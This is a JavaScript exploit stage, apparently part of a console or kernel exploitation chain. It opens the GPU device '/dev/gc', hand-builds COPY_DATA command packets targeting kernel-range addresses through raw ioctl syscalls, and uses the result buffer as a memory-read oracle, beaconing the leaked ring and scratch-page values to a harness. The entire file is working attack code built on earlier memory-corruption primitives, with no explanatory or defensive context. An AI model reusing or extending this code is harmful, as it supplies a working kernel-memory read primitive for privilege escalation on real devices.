// probe477 — mapping check: COPY_DATA reads the ring base 0xf800044000 and the
// scratch page 0xf800144000 (ring_base + 0x100000) back-to-back, no writes.
const READ = 0x40108129, FRAME = 0xc0488131, CLOSE = 0xc0088133;
let P = 0, F = 0, C = 0, ro = 0, fd = -1, ring = -1, scr = -1;
function zero(F) { for (let i = 0; i < 72; i++) write8(F + i, 0); }
function copytc(lo, hi) {
  zero(F);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000); write32(F + 0x0c, 0x00100002);
  write32(F + 0x10, lo); write32(F + 0x14, hi); write32(F + 0x18, 0x0000226e);
  write32(F + 0x1c, 0);
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  F = malloc(72); C = malloc(8); ro = malloc(16);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  globalThis.POC_ROUNDS = 6;
  globalThis.PROBE_OUTPUTS = [{ tag: 'r', addr: ro, length: 16 }];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function oracle() { return Number((u64(ro) >> 8n) & 0xffffffffn); }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const FR = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: tag });
  const RD = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: tag });
  const CL = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: tag });
  const ER = { address: t.errno_fn, args: [], tag: 'errno' };
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, ER];
  if (R === 1) { copytc(0x00044000, 0x000000f8); return [FR('r'), CL('xr'), ER]; }
  if (R === 2) return [RD('rr'), ER];
  if (R === 3) { copytc(0x00144000, 0x000000f8); return [FR('s'), CL('xs'), ER]; }
  if (R === 4) return [RD('rs'), ER];
  return [ER];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const n = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  if (R === 0) { fd = n(v[1]); beacon('P477O', `fd=${fd}`); return false; }
  if (R === 2) { ring = oracle(); beacon('P477A', `ring=0x${ring.toString(16)}`); return false; }
  if (R === 4) { scr = oracle(); beacon('P477B', `scratch=0x${scr.toString(16)}`); return false; }
  if (R === 5) { beacon('P477', `ring=0x${ring.toString(16)}|scratch=0x${scr.toString(16)}|ringOK=${ring === 0xc0023f00 ? 1 : 0}|scrMapped=${scr !== 0xff00000 ? 1 : 0}`); return false; }
  return false;
}
function poc_finish() {}
